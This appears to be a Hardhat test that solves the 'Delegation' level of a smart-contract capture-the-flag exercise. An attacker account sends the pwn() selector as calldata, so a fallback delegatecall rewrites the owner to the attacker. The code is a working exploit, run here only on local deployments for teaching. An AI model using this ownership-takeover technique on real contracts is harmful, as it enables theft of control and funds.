const { expect } = require("chai");
const { ethers } = require("hardhat");

describe("Level 6 - Delegation", function () {
  it("should take ownership via delegatecall", async function () {
    const [owner, attacker] = await ethers.getSigners();

    // deploy Delegate first, then Delegation pointing to it
    const Delegate = await ethers.getContractFactory("Delegate");
    const delegate = await Delegate.deploy(owner.address);
    await delegate.deployed();

    const Delegation = await ethers.getContractFactory("Delegation");
    const delegation = await Delegation.deploy(delegate.address);
    await delegation.deployed();

    expect(await delegation.owner()).to.equal(owner.address);

    // send a tx with pwn() function selector as calldata
    // delegation's fallback will delegatecall to delegate
    // which runs pwn() but in delegation's storage context
    const pwnSig = ethers.utils.keccak256(
      ethers.utils.toUtf8Bytes("pwn()")
    ).slice(0, 10);

    await attacker.sendTransaction({
      to: delegation.address,
      data: pwnSig,
      gasLimit: 100000,
    });

    expect(await delegation.owner()).to.equal(attacker.address);
  });
});
